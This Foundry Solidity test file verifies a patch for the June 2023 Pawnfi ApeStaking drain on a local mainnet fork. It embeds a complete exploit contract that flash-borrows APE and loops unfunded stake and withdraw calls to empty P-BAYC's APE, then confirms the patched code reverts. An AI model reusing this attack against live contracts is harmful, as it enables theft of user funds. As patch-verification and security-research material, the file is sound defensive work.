// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Pawnfi ApeStaking drain (June 2023).
//
// The fix (patch/fix.diff): ApeStaking.depositAndBorrowApeAndStake() requires
// borrowAmount + cashAmount (the APE the caller supplies in this call) to equal
// nftAmount + nftPairAmount (the APE it stakes). Before, a call with both amounts at 0
// still staked APE: ApeCoinStaking pulled it from the P-BAYC contract's own balance,
// and withdrawApeCoin() later paid it to the caller. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode. It is etched over the ApeStaking implementation that the proxy
// 0x0B89...aFa0 delegatecalls into.
//
// Run offline: _shared/run_poc.sh 2023-06-Pawnfi_exp --match-path test/Pawnfi_patch.sol -vv

interface PatchApeStakingStorage {
    struct DepositInfo {
        uint256[] mainTokenIds;
        uint256[] bakcTokenIds;
    }

    struct StakingInfo {
        address nftAsset;
        uint256 cashAmount;
        uint256 borrowAmount;
    }
}

interface PatchApeCoinStaking {
    struct SingleNft {
        uint32 tokenId;
        uint224 amount;
    }

    struct PairNftDepositWithAmount {
        uint32 mainTokenId;
        uint32 bakcTokenId;
        uint184 amount;
    }

    struct PairNftWithdrawWithAmount {
        uint32 mainTokenId;
        uint32 bakcTokenId;
        uint184 amount;
        bool isUncommit;
    }

    struct TimeRange {
        uint48 startTimestampHour;
        uint48 endTimestampHour;
        uint96 rewardsPerHour;
        uint96 capPerPosition;
    }
}

interface IPatchApeStaking {
    function depositAndBorrowApeAndStake(
        PatchApeStakingStorage.DepositInfo memory depositInfo,
        PatchApeStakingStorage.StakingInfo memory stakingInfo,
        PatchApeCoinStaking.SingleNft[] memory _nfts,
        PatchApeCoinStaking.PairNftDepositWithAmount[] memory _nftPairs
    ) external;

    function withdrawApeCoin(
        address nftAsset,
        PatchApeCoinStaking.SingleNft[] memory _nfts,
        PatchApeCoinStaking.PairNftWithdrawWithAmount[] memory _nftPairs
    ) external;

    function setCollectRate(uint256 newCollectRate) external;

    function pools(uint256)
        external
        view
        returns (
            uint48 lastRewardedTimestampHour,
            uint16 lastRewardsRangeIndex,
            uint96 stakedAmount,
            uint96 accumulatedRewardsPerShare
        );

    function getTimeRangeBy(uint256 _poolId, uint256 _index) external view returns (PatchApeCoinStaking.TimeRange memory);

    function nftPosition(uint256 poolId, uint256 tokenId) external view returns (uint256 stakedAmount, int256 rewardsDebt);
}

interface IPatchPToken is IERC20 {
    function randomTrade(uint256 nftIdCount) external returns (uint256[] memory nftIds);
}

Uni_Pair_V3 constant UNI_POOL = Uni_Pair_V3(0xAc4b3DacB91461209Ae9d41EC517c2B9Cb1B7DAF);
IERC20 constant APE = IERC20(0x4d224452801ACEd8B2F0aebE155379bb5D594381);
ICErc20Delegate constant SAPE = ICErc20Delegate(payable(0x73625745eD66F0d4C68C91613086ECe1Fc5a0119));
ICErc20Delegate constant ISAPE = ICErc20Delegate(payable(0x3B2da9304bd1308Dc0d1b2F9c3C14F4CF016a955));
ICErc20Delegate constant CETHER = ICErc20Delegate(payable(0x37B614714e96227D81fFffBdbDc4489e46eAce8C));
ICErc20Delegate constant IPBAYC = ICErc20Delegate(payable(0x9C1c49B595D5c25F0Ccc465099E6D9d0a1E5aB37));
IPatchPToken constant PBAYC = IPatchPToken(0x5f0A4a59C8B39CDdBCf0C683a6374655b4f5D76e);
IERC721 constant BAYC = IERC721(0xBC4CA0EdA7647A8aB7C2061c2E118A18a936f13D);
ICointroller constant UNITROLLER = ICointroller(0x0518b21F49548427EF0c16Ff26Ce8a05295F7454);
ISimplePriceOracle constant ORACLE = ISimplePriceOracle(0x01b7234e6b24003e88b4e22d0a8d574432d3dFF6);
IPatchApeStaking constant APE_STAKING = IPatchApeStaking(0x0B89032E2722b103386aDCcaE18B2F5D4986aFa0); // Pawnfi proxy
IPatchApeStaking constant APE_COIN_STAKING = IPatchApeStaking(0x5954aB967Bc958940b7EB73ee84797Dc8a2AFbb9); // Yuga
address constant APE_STAKING_IMPL = 0x85018CF6F53c8bbD03c3137E71F4FCa226cDa92C;
uint256 constant BAYC_ID = 9829;

/// Shared steps: obtain BAYC #9829 through Pawnfi (isAPE collateral -> borrow P-BAYC ->
/// randomTrade) and register it with ApeStaking; stake and withdraw APE for it.
abstract contract PawnfiActor {
    function _bootstrapBayc() internal returns (uint256 nftId) {
        APE.approve(address(SAPE), APE.balanceOf(address(this)));
        SAPE.mint(APE.balanceOf(address(this)));
        SAPE.approve(address(ISAPE), SAPE.balanceOf(address(this)));
        ISAPE.mint(SAPE.balanceOf(address(this)));

        address[] memory cTokens = new address[](1);
        cTokens[0] = address(ISAPE);
        UNITROLLER.enterMarkets(cTokens);

        IPBAYC.borrow(1005 * 1e18);
        PBAYC.approve(address(PBAYC), PBAYC.balanceOf(address(this)));
        uint256[] memory nftIds = PBAYC.randomTrade(1);
        nftId = nftIds[0];

        BAYC.setApprovalForAll(address(APE_STAKING), true);
        APE_STAKING.setCollectRate(1e18);

        uint256[] memory mainTokenIds = new uint256[](1);
        mainTokenIds[0] = nftId;
        uint256[] memory bakcTokenIds;
        PatchApeCoinStaking.SingleNft[] memory nfts;
        PatchApeCoinStaking.PairNftDepositWithAmount[] memory nftPairs;
        APE_STAKING.depositAndBorrowApeAndStake(
            PatchApeStakingStorage.DepositInfo({mainTokenIds: mainTokenIds, bakcTokenIds: bakcTokenIds}),
            PatchApeStakingStorage.StakingInfo({nftAsset: address(BAYC), cashAmount: 0, borrowAmount: 0}),
            nfts,
            nftPairs
        );
    }

    function _nfts(uint256 amount) internal pure returns (PatchApeCoinStaking.SingleNft[] memory nfts) {
        nfts = new PatchApeCoinStaking.SingleNft[](1);
        nfts[0] = PatchApeCoinStaking.SingleNft({tokenId: uint32(BAYC_ID), amount: uint224(amount)});
    }

    function _stake(uint256 amount, uint256 cashAmount) internal {
        uint256[] memory none;
        PatchApeCoinStaking.PairNftDepositWithAmount[] memory nftPairs;
        APE_STAKING.depositAndBorrowApeAndStake(
            PatchApeStakingStorage.DepositInfo({mainTokenIds: none, bakcTokenIds: none}),
            PatchApeStakingStorage.StakingInfo({nftAsset: address(BAYC), cashAmount: cashAmount, borrowAmount: 0}),
            _nfts(amount),
            nftPairs
        );
    }

    function _withdraw(uint256 amount) internal {
        PatchApeCoinStaking.PairNftWithdrawWithAmount[] memory nftPairs;
        APE_STAKING.withdrawApeCoin(address(BAYC), _nfts(amount), nftPairs);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    receive() external payable {}
}

/// The DeFiHackLabs attack from test/Pawnfi_exp.sol (the inline testExploit /
/// uniswapV3FlashCallback), moved into its own contract so it can run against both versions.
contract PawnfiAttacker is PawnfiActor {
    function run() external {
        UNI_POOL.flash(address(this), 200_000 * 1e18, 0, new bytes(1));
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        _bootstrapBayc();
        _borrowEth();
        for (uint256 i; i < 20; ++i) {
            (, uint16 lastRewardsRangeIndex,,) = APE_COIN_STAKING.pools(1);
            PatchApeCoinStaking.TimeRange memory timeRange = APE_COIN_STAKING.getTimeRangeBy(1, lastRewardsRangeIndex);
            _stake(timeRange.capPerPosition, 0); // cashAmount = 0, borrowAmount = 0
            _withdraw(timeRange.capPerPosition);
        }
        uint256 rest = APE.balanceOf(address(PBAYC));
        _stake(rest, 0);
        _withdraw(rest);
        APE.transfer(address(UNI_POOL), 200_000 * 1e18 + fee0);
    }

    function _borrowEth() internal {
        (, uint256 accLiquidity,) = UNITROLLER.getAccountLiquidity(address(this));
        uint256 cashBalanceEth = CETHER.getCash();
        uint256 underlyingPrice = ORACLE.getUnderlyingPrice(address(CETHER));
        uint256 liquidity = (underlyingPrice * cashBalanceEth) / 1e18;
        if (liquidity <= accLiquidity) {
            CETHER.borrow(cashBalanceEth);
        } else {
            CETHER.borrow((accLiquidity * 1e18) / underlyingPrice);
        }
    }
}

/// An honest P-BAYC user: deposits a BAYC through ApeStaking, then stakes APE it pays for
/// itself (cashAmount) and withdraws it again.
contract HonestStaker is PawnfiActor {
    function bootstrap() external returns (uint256) {
        return _bootstrapBayc();
    }

    function stake(uint256 amount, uint256 cashAmount) external {
        APE.approve(address(APE_STAKING), cashAmount);
        _stake(amount, cashAmount);
    }

    function withdraw(uint256 amount) external {
        _withdraw(amount);
    }
}

contract PawnfiPatchTest is Test {
    // In the real attack tx ApeStaking moved 206,227.68 APE (borrowed from the sAPE pool)
    // into P-BAYC before the loop; the PoC deal()s the same balance into P-BAYC.
    uint256 constant PBAYC_APE = 206_227_682_165_404_022_135_955;
    string constant PATCHED_RUNTIME = "patch/runtime/0x85018cf6f53c8bbd03c3137e71f4fca226cda92c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_496_619);
        vm.label(address(APE_STAKING), "ApeStaking(proxy)");
        vm.label(APE_STAKING_IMPL, "ApeStaking(impl)");
        vm.label(address(PBAYC), "PBAYC");
        vm.label(address(APE), "APE");
        vm.label(address(CETHER), "CEther");
        // Same scaffolding as the PoC (test/Pawnfi_exp.sol).
        deal(address(APE), address(PBAYC), PBAYC_APE);
    }

    function _applyPatch() internal {
        vm.etch(APE_STAKING_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the loop empties P-BAYC's APE and the attacker keeps
    /// APE and ETH after repaying the flash loan.
    function test_vulnerable_unfundedStakesDrainPBayc() public {
        uint256 cetherCash = CETHER.getCash();
        PawnfiAttacker attacker = new PawnfiAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: P-BAYC APE after", APE.balanceOf(address(PBAYC)), 18);
        emit log_named_decimal_uint("vulnerable: attacker APE", APE.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker ETH", address(attacker).balance, 18);
        assertEq(APE.balanceOf(address(PBAYC)), 0, "P-BAYC drained");
        assertGt(APE.balanceOf(address(attacker)), 5_000 ether, "attacker keeps APE after repaying");
        assertGt(address(attacker).balance, 100 ether, "attacker keeps ETH borrowed from CEther");
        assertLt(CETHER.getCash(), cetherCash, "CEther lent ETH");
    }

    /// The patched contract: the same attack reverts on its first unfunded stake.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 cetherCash = CETHER.getCash();
        PawnfiAttacker attacker = new PawnfiAttacker();
        vm.expectRevert(bytes("amount"));
        attacker.run();
        emit log_named_decimal_uint("patched: P-BAYC APE after", APE.balanceOf(address(PBAYC)), 18);
        emit log_named_decimal_uint("patched: attacker APE", APE.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: attacker ETH", address(attacker).balance, 18);
        assertEq(APE.balanceOf(address(PBAYC)), PBAYC_APE, "P-BAYC keeps its APE");
        assertEq(APE.balanceOf(address(attacker)), 0, "attacker gets no APE");
        assertEq(address(attacker).balance, 0, "attacker gets no ETH");
        assertEq(CETHER.getCash(), cetherCash, "CEther keeps its ETH");
    }

    /// The patch keeps staking working: a stake the user pays for itself goes through,
    /// and withdrawing returns exactly that APE without touching P-BAYC's balance.
    function test_patched_fundedStakeAndWithdrawStillWork() public {
        _applyPatch();
        HonestStaker user = new HonestStaker();
        deal(address(APE), address(user), 200_000 ether);
        assertEq(user.bootstrap(), BAYC_ID);

        uint256 amount = 10_094 ether; // capPerPosition at this block
        deal(address(APE), address(user), amount);
        user.stake(amount, amount);
        (uint256 staked,) = APE_COIN_STAKING.nftPosition(1, BAYC_ID);
        assertEq(staked, amount, "position holds the user's APE");
        assertEq(APE.balanceOf(address(user)), 0, "user paid for the stake");
        assertEq(APE.balanceOf(address(PBAYC)), PBAYC_APE, "P-BAYC balance untouched by the stake");

        user.withdraw(amount);
        (staked,) = APE_COIN_STAKING.nftPosition(1, BAYC_ID);
        assertEq(staked, 0, "position emptied");
        assertEq(APE.balanceOf(address(user)), amount, "user got its APE back");
        assertEq(APE.balanceOf(address(PBAYC)), PBAYC_APE, "P-BAYC balance untouched by the withdraw");
    }

    /// A stake that is only partly paid for is rejected too.
    function test_patched_partlyFundedStakeReverts() public {
        _applyPatch();
        HonestStaker user = new HonestStaker();
        deal(address(APE), address(user), 200_000 ether);
        user.bootstrap();
        deal(address(APE), address(user), 1_000 ether);
        vm.expectRevert(bytes("amount"));
        user.stake(10_094 ether, 1_000 ether);
        assertEq(APE.balanceOf(address(PBAYC)), PBAYC_APE, "P-BAYC keeps its APE");
    }
}
